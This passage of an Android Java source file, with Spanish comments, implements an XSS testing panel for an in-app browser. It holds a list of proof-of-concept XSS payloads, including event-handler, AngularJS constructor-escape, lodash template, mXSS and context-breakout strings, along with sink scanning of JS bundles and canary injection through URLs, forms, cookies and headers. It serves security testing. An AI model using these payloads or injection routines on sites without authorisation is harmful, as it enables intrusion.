                + "}catch(e){return 'Error: ' + e;}})()";
        webView.evaluateJavascript(js, value -> showResult("Resultado JS", unquote(value)));
    }

    // Resolver expresiones XSS: inyecta el payload en un contenedor oculto
    // de la página actual y comprueba si ejecuta JavaScript. Los payloads
    // que empiezan por "javascript:" se evalúan como expresión JS; el resto
    // se inyecta con innerHTML (los manejadores de eventos como onerror sí
    // se ejecutan; las etiquetas <script> inyectadas así, no).
    private void testXssPayload() {
        String payload = xssPayload.trim();
        if (payload.isEmpty()) { Toast.makeText(this, "Escribe un payload XSS", Toast.LENGTH_SHORT).show(); return; }
        if (xssTestContext == null) xssTestContext = detectPayloadContext(payload);
        xssTestActive = true;
        xssAlertText = null;
        xssTestResult = "Probando payload…";
        renderNow();
        if (payload.toLowerCase(java.util.Locale.ROOT).startsWith("javascript:")) {
            String code = payload.substring("javascript:".length());
            String js = "(function(){try{var r = (" + code + ");"
                    + "return (r === undefined ? 'undefined' : (typeof r === 'object' ? JSON.stringify(r) : String(r)));"
                    + "}catch(e){return 'Error: ' + e;}})()";
            webView.evaluateJavascript(js, value -> {
                String result = unquote(value);
                xssTestResult = "Resultado del payload javascript:: " + result;
                recordContextTest(xssTestContext, !result.startsWith("Error"));
                xssTestContext = null;
                xssTestActive = false;
                renderNow();
            });
            return;
        }
        String js = "(function(){try{"
                + "var c = document.getElementById('browserdebug-xss-test');"
                + "if (!c) { c = document.createElement('div'); c.id = 'browserdebug-xss-test'; c.style.display = 'none'; document.body.appendChild(c); }"
                + "c.innerHTML = " + org.json.JSONObject.quote(payload) + ";"
                + "return 'ok';"
                + "}catch(e){return 'Error: ' + e;}})()";
        webView.evaluateJavascript(js, value -> {
            String inject = unquote(value);
            if (inject.startsWith("Error")) { xssTestResult = "No se pudo inyectar el payload: " + inject; recordContextTest(xssTestContext, false); xssTestContext = null; xssTestActive = false; renderNow(); return; }
            webView.postDelayed(() -> webView.evaluateJavascript(
                    "(function(){var c = document.getElementById('browserdebug-xss-test');"
                    + "if (!c) return JSON.stringify({nodos: -1});"
                    + "return JSON.stringify({nodos: c.childNodes.length, html: c.innerHTML.length});})()",
                    check -> finishXssTest(check)), 800);
        });
    }

    private void finishXssTest(String checkValue) {
        try {
            org.json.JSONObject check = new org.json.JSONObject(unquote(checkValue));
            int nodes = check.optInt("nodos", -1);
            if (xssAlertText != null) {
                xssTestResult = "VULNERABLE — el payload ejecutó JavaScript y disparó un diálogo con el texto: «" + xssAlertText + "».";
            } else if (nodes > 0) {
                xssTestResult = "Inyectado sin ejecución: el payload quedó en el DOM (" + nodes + " nodos) pero no disparó alert/confirm/prompt. Prueba un payload basado en eventos (onerror, onload) o revisa la consola por errores.";
            } else {
                xssTestResult = "Sin ejecución: el payload no dejó nodos en el DOM ni disparó diálogos. La página parece neutralizarlo (o el payload no es válido en este contexto).";
            }
        } catch (Exception e) {
            xssTestResult = "No se pudo comprobar el resultado: " + unquote(checkValue);
        }
        recordContextTest(xssTestContext, xssAlertText != null);
        xssTestContext = null;
        xssTestActive = false;
        renderNow();
    }

    // Generar payloads a base de los bundles escaneados: detecta librerías
    // conocidas por su nombre en la URL del bundle y propone payloads que
    // abusan de cada una, más payloads genéricos basados en eventos (los
    // que sí se ejecutan al inyectarse con innerHTML) y payloads por
    // contexto (atributo, script y CSS). Máx. 10, sin duplicados; cada
    // botón carga el payload y lo prueba directamente.
    private java.util.ArrayList<String> bundleUrls() {
        java.util.ArrayList<String> urls = new java.util.ArrayList<>();
        if (jsBundlesJson == null) return urls;
        try {
            org.json.JSONObject data = new org.json.JSONObject(jsBundlesJson);
            org.json.JSONArray items = data.optJSONArray("items");
            if (items != null) {
                for (int i = 0; i < items.length(); i++) {
                    org.json.JSONObject item = items.optJSONObject(i);
                    if (item != null) urls.add(item.optString("url", ""));
                }
            }
        } catch (Exception ignored) { }
        return urls;
    }

    private void generatePayloadsFromBundles() {
        if (jsBundlesJson == null) { Toast.makeText(this, "Primero analiza los bundles JS", Toast.LENGTH_SHORT).show(); return; }
        jsPayloadLabels.clear();
        jsPayloadValues.clear();
        jsPayloadContexts.clear();
        java.util.ArrayList<String> urls = bundleUrls();
        int sinkBefore = jsPayloadValues.size();
        for (String[] finding : jsSinkFindings) addPayload(finding[1], finding[2], finding.length > 3 ? finding[3] : "etiqueta");
        jsSinkPayloadCount = jsPayloadValues.size() - sinkBefore;
        addPayloadIfLibrary(urls, "jquery", "jQuery: usa el global $", "<img src=x onerror=\"jQuery('body').append('<svg onload=alert(document.domain)>')\">", "etiqueta");
        addPayloadIfLibrary(urls, "angular", "AngularJS: escape con constructor", "{{constructor.constructor('alert(document.domain)')()}}", "script");
        addPayloadIfLibrary(urls, "vue", "Vue: interpolación con constructor", "{{constructor.constructor('alert(document.domain)')()}}", "script");
        addPayloadIfLibrary(urls, "lodash", "lodash: _.template ejecuta JS", "<img src=x onerror=\"_.template('<%=alert(document.domain)%>')()\">", "script");
        addPayloadIfLibrary(urls, "underscore", "Underscore: _.template ejecuta JS", "<img src=x onerror=\"_.template('<%=alert(document.domain)%>')()\">", "script");
        addPayloadIfLibrary(urls, "react", "React: escapa por defecto, prueba evento", "<img src=x onerror=alert(document.domain)>", "etiqueta");
        addPayload("Genérico: img onerror", "<img src=x onerror=alert(document.domain)>", "etiqueta");
        addPayload("Genérico: svg onload", "<svg onload=alert(document.domain)>", "etiqueta");
        addPayload("Genérico: details ontoggle", "<details open ontoggle=alert(document.domain)>", "etiqueta");
        addPayload("Genérico: iframe srcdoc", "<iframe srcdoc=\"<script>alert(document.domain)</script>\">", "etiqueta");
        addPayload("Genérico: mXSS con math", "<math><mtext><script>alert(document.domain)</script></mtext></math>", "etiqueta");
        addPayload("Genérico: URL javascript:", "javascript:alert(document.domain)", "atributo");
        addPayload("Atributo: romper comillas con onmouseover", "\" onmouseover=alert(document.domain)", "atributo");
        addPayload("Atributo: onfocus con autofocus", "' autofocus onfocus=alert(document.domain) x='", "atributo");
        addPayload("Script: romper cadena con comilla", "';alert(document.domain);//", "script");
        addPayload("Script: cerrar script y abrir otro", "</script><script>alert(document.domain)</script>", "script");
        addPayload("CSS: cerrar style y abrir script", "</style><script>alert(document.domain)</script>", "css");
        addPayload("CSS: romper regla con llave", "x;}alert(document.domain);//", "css");
        renderNow();
    }

    private void addPayload(String label, String value, String context) {
        if (jsPayloadValues.size() >= 20 || jsPayloadValues.contains(value)) return;
        jsPayloadLabels.add(label);
        jsPayloadValues.add(value);
        jsPayloadContexts.add(context == null ? "etiqueta" : context);
    }

    private void addPayloadIfLibrary(java.util.ArrayList<String> urls, String needle, String label, String value, String context) {
        for (String url : urls) if (url.toLowerCase(java.util.Locale.ROOT).contains(needle)) { addPayload(label, value, context); return; }
    }

    // Sumideros peligrosos en el contenido de los bundles: {nombre, texto
    // a buscar, prefijo de la etiqueta del payload, payload, contexto}. El
    // conteo es por aparición del texto y puede incluir falsos positivos
    // (por ejemplo, eval( dentro de un nombre más largo); el resultado lo
    // dice tal cual y el payload decide si hay ejecución real.
    private static final String[][] JS_SINKS = {
        {"innerHTML", "innerHTML", "Sumidero innerHTML en ", "<img src=x onerror=alert(document.domain)>", "etiqueta"},
        {"outerHTML", "outerHTML", "Sumidero outerHTML en ", "<img src=x onerror=alert(document.domain)>", "etiqueta"},
        {"document.write", "document.write", "Sumidero document.write en ", "<script>alert(document.domain)</script>", "etiqueta"},
        {"document.writeln", "document.writeln", "Sumidero document.writeln en ", "<script>alert(document.domain)</script>", "etiqueta"},
        {"eval(", "eval(", "Sumidero eval() en ", "javascript:alert(document.domain)", "script"},
        {"Function(", "Function(", "Sumidero Function() en ", "javascript:alert(document.domain)", "script"},
        {"insertAdjacentHTML", "insertAdjacentHTML", "Sumidero insertAdjacentHTML en ", "<img src=x onerror=alert(document.domain)>", "etiqueta"},
        {".html(", ".html(", "Sumidero jQuery .html() en ", "<img src=x onerror=\"jQuery('body').append('<svg onload=alert(document.domain)>')\">", "etiqueta"},
        {"dangerouslySetInnerHTML", "dangerouslySetInnerHTML", "Sumidero dangerouslySetInnerHTML en ", "<img src=x onerror=alert(document.domain)>", "etiqueta"},
        {"v-html", "v-html", "Sumidero Vue v-html en ", "<img src=x onerror=alert(document.domain)>", "etiqueta"},
    };

    private void analyzeBundleSinks() {
        if (jsBundlesJson == null) { Toast.makeText(this, "Primero analiza los bundles JS", Toast.LENGTH_SHORT).show(); return; }
        if (jsSinkAnalyzing) return;
        final java.util.ArrayList<String> urls = bundleUrls();
        if (urls.isEmpty()) { Toast.makeText(this, "No hay bundles para analizar", Toast.LENGTH_SHORT).show(); return; }
        jsSinkAnalyzing = true;
        jsSinkResults = "Analizando sumideros en " + Math.min(urls.size(), 5) + " bundles…";
        renderNow();
        new Thread(() -> {
            StringBuilder out = new StringBuilder();
            java.util.ArrayList<String[]> found = new java.util.ArrayList<>();
            int limit = Math.min(urls.size(), 5);
            for (int i = 0; i < limit; i++) {
                String url = urls.get(i);
                String shortName = bundleShortName(url);
                String src = fetchBundleText(url);
                if (src == null) { out.append("• ").append(shortName).append(": no se pudo descargar\n"); continue; }
                java.util.ArrayList<String> hits = new java.util.ArrayList<>();
                for (String[] sink : JS_SINKS) {
                    int n = countOccurrences(src, sink[1]);
                    if (n > 0) {
                        hits.add(sink[0] + " ×" + n);
                        found.add(new String[]{shortName, sink[2] + shortName, sink[3], sink[4]});
                    }
                }
                if (hits.isEmpty()) out.append("• ").append(shortName).append(": sin sumideros detectados\n");
                else out.append("• ").append(shortName).append(": ").append(android.text.TextUtils.join(", ", hits)).append("\n");
            }
            final String results = out.toString();
            final java.util.ArrayList<String[]> findings = found;
            runOnUiThread(() -> {
                jsSinkAnalyzing = false;
                jsSinkResults = results;
                jsSinkFindings = findings;
                generatePayloadsFromBundles();
            });
        }).start();
    }

    private String fetchBundleText(String url) {
        java.net.HttpURLConnection conn = null;
        try {
            conn = (java.net.HttpURLConnection) new java.net.URL(url).openConnection();
            conn.setConnectTimeout(5000);
            conn.setReadTimeout(10000);
            conn.setRequestProperty("User-Agent", "BrowserDebug/1.6");
            conn.setInstanceFollowRedirects(true);
            if (conn.getResponseCode() != java.net.HttpURLConnection.HTTP_OK) return null;
            java.io.InputStream in = conn.getInputStream();
            byte[] buf = new byte[8192];
            java.io.ByteArrayOutputStream out = new java.io.ByteArrayOutputStream();
            int read;
            int total = 0;
            while ((read = in.read(buf)) != -1) {
                total += read;
                if (total > 200 * 1024) break;
                out.write(buf, 0, read);
            }
            in.close();
            return new String(out.toByteArray(), java.nio.charset.StandardCharsets.UTF_8);
        } catch (Exception e) {
            return null;
        } finally {
            if (conn != null) conn.disconnect();
        }
    }

    private int countOccurrences(String text, String needle) {
        int count = 0;
        int idx = 0;
        while ((idx = text.indexOf(needle, idx)) >= 0) { count++; idx += needle.length(); }
        return count;
    }

    private String bundleShortName(String url) {
        String clean = shortUrl(url);
        int slash = clean.lastIndexOf('/');
        return slash >= 0 ? clean.substring(slash + 1) : clean;
    }

    // DNS: pestaña desplegable con las resoluciones del dominio/host actual
    // y de los hosts de los bundles escaneados. La resolución usa el DNS
    // del teléfono (InetAddress) en un hilo aparte; cada host se despliega
    // con sus IPs y se conserva entre repintados.
    private void showDnsPanel() {
        addPanelText("DNS · dominio y host", NEON_BLUE_HEADING);
        String pageHost = currentPageHost();
        addPanelText(pageHost == null ? "Carga una página para ver su dominio." : "Dominio actual: " + pageHost, Color.LTGRAY);
        addPanelButton(dnsResolving ? "Resolviendo DNS…" : "Resolver DNS", v -> resolveDns());
        java.util.ArrayList<String> hosts = dnsHosts();
        if (hosts.isEmpty()) { addPanelText("Sin hosts para resolver.", Color.LTGRAY); return; }
        for (String host : hosts) {
            boolean expanded = dnsExpanded.contains(host);
            boolean isPage = host.equals(pageHost);
            addPanelButton((expanded ? "▼ " : "▶ ") + host + (isPage ? "  •  página actual" : ""), v -> {
                if (dnsExpanded.contains(host)) dnsExpanded.remove(host); else dnsExpanded.add(host);
                renderNow();
            });
            if (expanded) {
                java.util.ArrayList<String> ips = dnsResults.get(host);
                if (ips == null) addPanelText("  Aún sin resolver. Toca «Resolver DNS».", Color.LTGRAY);
                else if (ips.isEmpty()) addPanelText("  No se pudo resolver este host.", Color.rgb(255, 120, 120));
                else for (String ip : ips) addPanelText("  • " + ip, Color.rgb(215, 220, 230));
            }
        }
    }

    private String currentPageHost() {
        try {
            String url = webView.getUrl();
            if (url == null) return null;
            return Uri.parse(url).getHost();
        } catch (Exception e) {
            return null;
        }
    }

    private java.util.ArrayList<String> dnsHosts() {
        java.util.LinkedHashSet<String> hosts = new java.util.LinkedHashSet<>();
        String pageHost = currentPageHost();
        if (pageHost != null) hosts.add(pageHost);
        for (String url : bundleUrls()) {
            try {
                String host = Uri.parse(url).getHost();
                if (host != null) hosts.add(host);
            } catch (Exception ignored) { }
        }
        return new java.util.ArrayList<>(hosts);
    }

    private void resolveDns() {
        final java.util.ArrayList<String> hosts = dnsHosts();
        if (hosts.isEmpty()) { Toast.makeText(this, "No hay hosts para resolver", Toast.LENGTH_SHORT).show(); return; }
        if (dnsResolving) return;
        dnsResolving = true;
        renderNow();
        new Thread(() -> {
            for (String host : hosts) {
                java.util.ArrayList<String> ips = new java.util.ArrayList<>();
                try {
                    for (java.net.InetAddress addr : java.net.InetAddress.getAllByName(host)) ips.add(addr.getHostAddress());
                } catch (Exception ignored) { }
                dnsResults.put(host, ips);
                dnsExpanded.add(host);
            }
            runOnUiThread(() -> { dnsResolving = false; renderNow(); });
        }).start();
    }

    // Herramienta OWASP (v1.7): secciones desplegables con cobertura XSS,
    // canarios de reflejo, sondeo de caracteres críticos, detección de WAF,
    // CSP y cookies HttpOnly. El estado de cada sección (abierta/cerrada)
    // y los resultados se conservan entre repintados; la cobertura es por
    // página (origen + ruta) y se limpia al navegar a otra página.
    private void showOwaspPanel() {
        addPanelText("OWASP · pruebas XSS", NEON_BLUE_HEADING);
        addPanelText("Escaneo automático, cobertura, canarios, autollenado, caracteres críticos, WAF, CSP y cookies. Toca cada sección para desplegarla.", Color.LTGRAY);
        owaspSection("SCAN", "Escaneo automático");
        if (owaspExpanded.contains("SCAN")) showScanSection();
        // v3.5: ideas de FZZ (recon, auto-parámetros, safe-check).
        owaspSection("FZZ", "FZZ · recon y comprobación segura");
        if (owaspExpanded.contains("FZZ")) showFzzSection();
        owaspSection("COV", "Cobertura de entradas, sumideros y contextos");
        if (owaspExpanded.contains("COV")) showCoverageSection();
        owaspSection("CAN", "Canario · puntos de reflejo");
        if (owaspExpanded.contains("CAN")) showCanarySection();
        owaspSection("AUTO", "Autollenado de formularios");
        if (owaspExpanded.contains("AUTO")) showAutofillSection();
        owaspSection("CHR", "Caracteres críticos");
        if (owaspExpanded.contains("CHR")) showProbeSection();
        owaspSection("WAF", "Filtros y WAF");
        if (owaspExpanded.contains("WAF")) showWafSection();
        owaspSection("CSP", "Content-Security-Policy");
        if (owaspExpanded.contains("CSP")) showCspSection();
        owaspSection("CK", "Cookies · HttpOnly");
        if (owaspExpanded.contains("CK")) showCookieSection();
    }

    private void owaspSection(String key, String title) {
        boolean open = owaspExpanded.contains(key);
        addPanelButton((open ? "▼ " : "▶ ") + title, v -> {
            if (owaspExpanded.contains(key)) owaspExpanded.remove(key); else owaspExpanded.add(key);
            renderNow();
        });
    }

    private String contextName(String ctx) {
        switch (ctx) {
            case "atributo": return "atributo";
            case "comentario": return "comentario";
            case "script": return "script";
            case "css": return "CSS";
            case "titulo": return "título";
            case "texto": return "texto";
            default: return "entre etiquetas";
        }
    }

    private String pageCoverageKey() {
        try {
            String url = webView.getUrl();
            if (url == null) return null;
            Uri u = Uri.parse(url);
            return u.getScheme() + "://" + u.getHost() + (u.getPath() == null ? "" : u.getPath());
        } catch (Exception e) {
            return null;
        }
    }

    private void clearCoverageState() {
        coverageInputsJson = null;
        coverageDiscovering = false;
        coverageFormFields.clear();
        coverageGetParams.clear();
        coverageCookies.clear();
        coverageJsonFields.clear();
        coverageTested.clear();
        coverageResults.clear();
        coveragePageKey = null;
        coveragePendingTest = null;
        coveragePendingKind = null;
        coveragePendingPageKey = null;
        pageSinkResults = null;
    }

    private int countTested(String prefix) {
        int n = 0;
        for (String k : coverageTested) if (k.startsWith(prefix)) n++;
        return n;
    }

    private int countPostFields() {
        int n = 0;
        for (String f : coverageFormFields) if (f.endsWith("|POST")) n++;
        return n;
    }

    private String percent(int part, int total) {
        return total == 0 ? "0" : String.valueOf(Math.round(part * 100.0 / total));
    }

    private String coverageBar(int part, int total) {
        int filled = total == 0 ? 0 : (int) Math.round(part * 10.0 / total);
        StringBuilder bar = new StringBuilder();
        for (int i = 0; i < 10; i++) bar.append(i < filled ? "█" : "░");
        return bar.toString();
    }

    private void recordContextTest(String context, boolean vulnerable) {
        if (context == null) context = "etiqueta";
        Integer n = contextTests.get(context);
        contextTests.put(context, (n == null ? 0 : n) + 1);
        if (vulnerable) {
            Integer h = contextHits.get(context);
            contextHits.put(context, (h == null ? 0 : h) + 1);
        }
    }

    private String detectPayloadContext(String payload) {
        String p = payload.trim().toLowerCase(java.util.Locale.ROOT);
        if (p.startsWith("javascript:")) return "atributo";
        if (p.contains("</script")) return "script";
        if (p.contains("</style") || p.contains("expression(")) return "css";
        if (p.startsWith("\"") || p.startsWith("'")) {
            if (p.contains(" on") && p.contains("=")) return "atributo";
            return "script";
        }
        return "etiqueta";
    }

    private void showCoverageSection() {
        if (coverageInputsJson == null) {
            addPanelText("Descubriendo puntos de entrada de la página…", Color.LTGRAY);
            discoverEntryPoints();
            return;
        }
        int formTotal = coverageFormFields.size();
        int formTested = countTested("form:");
        int postTotal = countPostFields();
        int postTested = countTested("post:");
        int getTotal = coverageGetParams.size();
        int getTested = countTested("get:");
        int cookieTotal = coverageCookies.size();
        int cookieTested = countTested("cookie:");
        int jsonTotal = coverageJsonFields.size();
        int jsonTested = countTested("json:");
        int headerTested = countTested("header:");
        int total = formTotal + getTotal + cookieTotal + jsonTotal + 2;
        int tested = formTested + getTested + cookieTested + jsonTested + headerTested;
        addPanelText("Cobertura total: " + tested + "/" + total + " puntos probados (" + percent(tested, total) + "%)", Color.WHITE);
        addPanelText(coverageBar(tested, total), NEON_BLUE_HEADING);
        addPanelText("Formularios: " + formTested + "/" + formTotal + " campos  •  Parámetros GET: " + getTested + "/" + getTotal
                + "  •  Cuerpos POST: " + postTested + "/" + postTotal
                + "  •  Cabeceras: " + headerTested + "/2 (User-Agent, Referer)"
                + "  •  Cookies: " + cookieTested + "/" + cookieTotal
                + "  •  Campos JSON/XML: " + jsonTested + "/" + jsonTotal, Color.rgb(215, 220, 230));
        addPanelText("«Probar» envía el canario a ese punto de entrada y busca dónde se refleja. Un punto probado cuenta para la cobertura aunque no se refleje.", Color.LTGRAY);
        addPanelButton("Volver a descubrir puntos de entrada", v -> discoverEntryPoints());
        int shown = 0;
        for (String f : coverageFormFields) {
            if (shown >= 12) break;
            String[] parts = f.split("\\|", -1);
            if (parts.length < 3) continue;
            String key = ("POST".equals(parts[2]) ? "post:" : "form:") + parts[0] + ":" + parts[1];
            addCoverageTestButton(key, parts[2] + " · " + parts[1]);
            shown++;
        }
        for (String p : coverageGetParams) {
            if (shown >= 12) break;
            addCoverageTestButton("get:" + p, "GET · " + p);
            shown++;
        }
        for (String c : coverageCookies) {
            if (shown >= 12) break;
            addCoverageTestButton("cookie:" + c, "Cookie · " + c);
            shown++;
        }
        for (String j : coverageJsonFields) {
            if (shown >= 12) break;
            addCoverageTestButton("json:" + j, "JSON · " + j);
            shown++;
        }
        if (shown < 12) { addCoverageTestButton("header:User-Agent", "Cabecera · User-Agent"); shown++; }
        if (shown < 12) { addCoverageTestButton("header:Referer", "Cabecera · Referer"); shown++; }
        int all = formTotal + getTotal + cookieTotal + jsonTotal + 2;
        if (all > 12) addPanelText("…y " + (all - 12) + " puntos más. Prueba los visibles para subir la cobertura.", Color.LTGRAY);
        if (!coverageResults.isEmpty()) {
            StringBuilder out = new StringBuilder("Resultados:\n");
            for (java.util.Map.Entry<String, String> e : coverageResults.entrySet()) out.append("• ").append(e.getKey()).append(": ").append(e.getValue()).append("\n");
            addPanelText(out.toString(), Color.rgb(215, 220, 230));
        }
        addPanelText("Puntos de salida (sumideros)", Color.WHITE);
        if (jsSinkFindings.isEmpty() && jsSinkResults == null) addPanelText("Aún no se han analizado los sumideros de los bundles. Hazlo en el panel JS («Analizar sumideros en bundles»).", Color.LTGRAY);
        else {
            addPanelText("Sumideros analizados en bundles: " + jsSinkFindings.size() + " hallazgos, con payload generado en " + jsSinkPayloadCount + "/" + jsSinkFindings.size() + " (tope de 10 payloads).", Color.rgb(215, 220, 230));
            if (jsSinkResults != null) addPanelText(jsSinkResults, Color.rgb(215, 220, 230));
        }
        addPanelButton("Analizar sumideros en los scripts de la página", v -> analyzePageSinks());
        if (pageSinkResults != null) addPanelText(pageSinkResults, Color.rgb(215, 220, 230));
        addPanelText("Variedad de contextos HTML/JS", Color.WHITE);
        addPanelText(contextSummary(), Color.rgb(215, 220, 230));
        if (coverageUaBackup != null) addPanelButton("Restaurar User-Agent original", v -> { webView.getSettings().setUserAgentString(coverageUaBackup); coverageUaBackup = null; Toast.makeText(this, "User-Agent restaurado", Toast.LENGTH_SHORT).show(); renderNow(); });
    }

    private void addCoverageTestButton(String key, String label) {
        String done = coverageTested.contains(key) ? "✓ " : "";
        addPanelButton(done + "Probar " + label, v -> testEntryPoint(key));
    }

    private String contextSummary() {
        String[] contexts = {"etiqueta", "atributo", "comentario", "script", "css"};
        String[] names = {"entre etiquetas", "atributo", "comentario", "script", "CSS"};
        int totalTests = 0;
        for (Integer n : contextTests.values()) totalTests += n;
        int covered = 0;
        StringBuilder out = new StringBuilder();
        for (int i = 0; i < contexts.length; i++) {
            Integer tests = contextTests.get(contexts[i]);
            Integer hits = contextHits.get(contexts[i]);
            Integer canary = canaryContextCounts.get(contexts[i]);
            int t = tests == null ? 0 : tests;
            int h = hits == null ? 0 : hits;
            int c = canary == null ? 0 : canary;
            if (t > 0 || c > 0) covered++;
            out.append("• ").append(names[i]).append(": ").append(t).append(" pruebas de payload");
            if (totalTests > 0) out.append(" (").append(percent(t, totalTests)).append("%)");
            out.append(", ").append(h).append(" con ejecución, ").append(c).append(" reflejos de canario\n");
        }
        out.append("Contextos cubiertos: ").append(covered).append("/5");
        return out.toString();
    }

    private void discoverEntryPoints() {
        if (coverageDiscovering) return;
        coverageDiscovering = true;
        String js = "JSON.stringify((function(){"
                + "var forms = [];"
                + "for (var i = 0; i < document.forms.length; i++) {"
                + "var f = document.forms[i]; var fields = [];"
                + "for (var j = 0; j < f.elements.length; j++) { var el = f.elements[j]; if (el.name) fields.push({name: el.name, type: el.type || 'text'}); }"
                + "forms.push({method: (f.method || 'get').toLowerCase(), action: f.action || '', fields: fields});"
                + "}"
                + "var params = [];"
                + "try { new URLSearchParams(location.search).forEach(function(v, k){ if (params.indexOf(k) < 0) params.push(k); }); } catch(e){}"
                + "var cookies = [];"
                + "try { document.cookie.split(';').forEach(function(c){ var n = c.split('=')[0].trim(); if (n) cookies.push(n); }); } catch(e){}"
                + "var jsonFields = [];"
                + "try { document.querySelectorAll('script[type=\"application/json\"]').forEach(function(s){"
                + "try { var o = JSON.parse(s.textContent); Object.keys(o).forEach(function(k){ if (jsonFields.indexOf(k) < 0) jsonFields.push(k); }); } catch(e){} }); } catch(e){}"
                + "return {forms: forms, getParams: params, cookies: cookies, jsonFields: jsonFields};"
                + "})())";
        webView.evaluateJavascript(js, value -> {
            coverageDiscovering = false;
            coverageInputsJson = unquote(value);
            parseCoverageInputs(coverageInputsJson);
            if (scanRunning && scanAwaitingDiscover) {
                scanAwaitingDiscover = false;
                buildScanCanarySteps();
                advanceScanForStep(scanCurrentId);
            }
            if (activePanel.equals("OWASP")) renderNow();
        });
    }

    private void parseCoverageInputs(String json) {
        coverageFormFields.clear();
        coverageGetParams.clear();
        coverageCookies.clear();
        coverageJsonFields.clear();
        try {
            org.json.JSONObject data = new org.json.JSONObject(json);
            org.json.JSONArray forms = data.optJSONArray("forms");
            if (forms != null) {
                for (int i = 0; i < forms.length(); i++) {
                    org.json.JSONObject form = forms.optJSONObject(i);
                    if (form == null) continue;
                    String method = form.optString("method", "get").toUpperCase(java.util.Locale.ROOT);
                    org.json.JSONArray fields = form.optJSONArray("fields");
                    if (fields == null) continue;
                    for (int j = 0; j < fields.length(); j++) {
                        org.json.JSONObject field = fields.optJSONObject(j);
                        if (field != null) coverageFormFields.add(i + "|" + field.optString("name") + "|" + method);
                    }
                }
            }
            addStrings(coverageGetParams, data.optJSONArray("getParams"));
            addStrings(coverageCookies, data.optJSONArray("cookies"));
            addStrings(coverageJsonFields, data.optJSONArray("jsonFields"));
        } catch (Exception ignored) { }
    }

    private void addStrings(java.util.ArrayList<String> out, org.json.JSONArray arr) {
        if (arr == null) return;
        for (int i = 0; i < arr.length(); i++) { String s = arr.optString(i); if (s != null && !s.isEmpty()) out.add(s); }
    }

    private void armPendingTest(String key, String kind) {
        coveragePendingTest = key;
        coveragePendingKind = kind;
        coveragePendingPageKey = pageCoverageKey();
    }

    private boolean checkCanary() {
        if (canaryToken == null || canaryToken.trim().isEmpty()) { Toast.makeText(this, "Escribe un canario primero", Toast.LENGTH_SHORT).show(); return false; }
        return true;
    }

    private void testEntryPoint(String key) {
        if (!checkCanary()) return;
        String token = canaryToken.trim();
        coverageTested.add(key);
        if (key.startsWith("get:")) {
            String name = key.substring(4);
            armPendingTest(key, "canary");
            String js = "(function(){var u = new URL(location.href); u.searchParams.set(" + org.json.JSONObject.quote(name) + ", " + org.json.JSONObject.quote(token) + "); location.href = u.toString();})()";
            webView.evaluateJavascript(js, null);
        } else if (key.startsWith("form:") || key.startsWith("post:")) {
            String[] parts = key.split(":", 3);
            if (parts.length < 3) return;
            armPendingTest(key, "canary");
            String js = "(function(){var f = document.forms[" + parts[1] + "]; if (!f) return 'sin formulario';"
                    + "var els = f.elements[" + org.json.JSONObject.quote(parts[2]) + "];"
                    + "if (!els) return 'sin campo';"
                    + "var el = (els.length !== undefined && els.tagName === undefined) ? els[0] : els;"
                    + "el.value = " + org.json.JSONObject.quote(token) + ";"
                    + "f.submit(); return 'ok';})()";
            webView.evaluateJavascript(js, null);
        } else if (key.startsWith("cookie:")) {
            String name = key.substring(7);
            String url = webView.getUrl();
            if (url == null) return;
            android.webkit.CookieManager.getInstance().setCookie(url, name + "=" + Uri.encode(token) + "; Path=/");
            android.webkit.CookieManager.getInstance().flush();
            armPendingTest(key, "canary");
            webView.reload();
        } else if (key.equals("header:User-Agent")) {
            if (coverageUaBackup == null) coverageUaBackup = webView.getSettings().getUserAgentString();
            webView.getSettings().setUserAgentString(token);
            armPendingTest(key, "canary");
            webView.reload();
        } else if (key.equals("header:Referer")) {
            String url = webView.getUrl();
            if (url == null) return;
            java.util.HashMap<String, String> headers = new java.util.HashMap<>();
            headers.put("Referer", token);
            armPendingTest(key, "canary");
            webView.loadUrl(url, headers);
        } else if (key.startsWith("json:")) {
            String field = key.substring(5);
            String qField = org.json.JSONObject.quote(field);
            String js = "(function(){var n = 0;"
                    + "document.querySelectorAll('script[type=\"application/json\"]').forEach(function(s){"
                    + "try { var o = JSON.parse(s.textContent); if (" + qField + " in o) { o[" + qField + "] = " + org.json.JSONObject.quote(token) + "; s.textContent = JSON.stringify(o); n++; } } catch(e){} });"
                    + "return n;})()";
            webView.evaluateJavascript(js, value -> {
                int n = 0;
                try { n = Integer.parseInt(unquote(value)); } catch (Exception ignored) { }
                coverageResults.put(key, n > 0 ? "valor insertado en " + n + " bloque(s) JSON" : "campo no encontrado en bloques JSON");
                if (scanRunning) advanceScanForStep(scanCurrentId);
                if (activePanel.equals("OWASP")) renderNow();
            });
        }
        renderNow();
    }

    private void showCanarySection() {
        addPanelText("Envía un identificador único (canario) en un parámetro URL, un formulario, una cabecera o una cookie, y busca dónde aterriza en el HTML/DOM. El canario no ejecuta nada: solo marca el dato.", Color.LTGRAY);
        EditText canaryInput = new EditText(this);
        canaryInput.setSingleLine(true);
        canaryInput.setTextColor(Color.WHITE);
        canaryInput.setHintTextColor(Color.LTGRAY);
        canaryInput.setHint("testxss9988");
        canaryInput.setTextSize(12);
        canaryInput.setPadding(dp(8), dp(6), dp(8), dp(6));
        canaryInput.setBackgroundColor(Color.rgb(43, 48, 58));
        canaryInput.setText(canaryToken);
        canaryInput.addTextChangedListener(new android.text.TextWatcher() {
            public void beforeTextChanged(CharSequence s, int st, int c, int a) { }
            public void onTextChanged(CharSequence s, int st, int before, int count) { canaryToken = s.toString(); }
            public void afterTextChanged(android.text.Editable e) { }
        });
        panelContent.addView(canaryInput, new LinearLayout.LayoutParams(-1, dp(40)));
        addPanelButton("Enviar canario por URL (parámetro q)", v -> sendCanaryViaUrl());
        addPanelButton("Enviar canario por formulario (primer campo, con envío)", v -> sendCanaryViaForm());
        addPanelButton("Enviar canario por User-Agent", v -> sendCanaryViaUa());
        addPanelButton("Enviar canario por Referer", v -> sendCanaryViaReferer());
        addPanelButton("Enviar canario por cookie", v -> sendCanaryViaCookie());
        addPanelButton("Buscar canario en la página actual", v -> { canarySearchTarget = null; findCanary(); });
        if (canaryResults != null) addPanelText(canaryResults, Color.rgb(215, 220, 230));
    }

    private void sendCanaryViaUrl() {
        if (!checkCanary()) return;
        armPendingTest("canary:url", "canary");
        String js = "(function(){var u = new URL(location.href); u.searchParams.set('q', " + org.json.JSONObject.quote(canaryToken.trim()) + "); location.href = u.toString();})()";
        webView.evaluateJavascript(js, null);
        canaryResults = "Canario enviado por URL (q=" + canaryToken.trim() + "). Esperando a que cargue la página…";
        renderNow();
    }

    private void sendCanaryViaForm() {
        if (!checkCanary()) return;
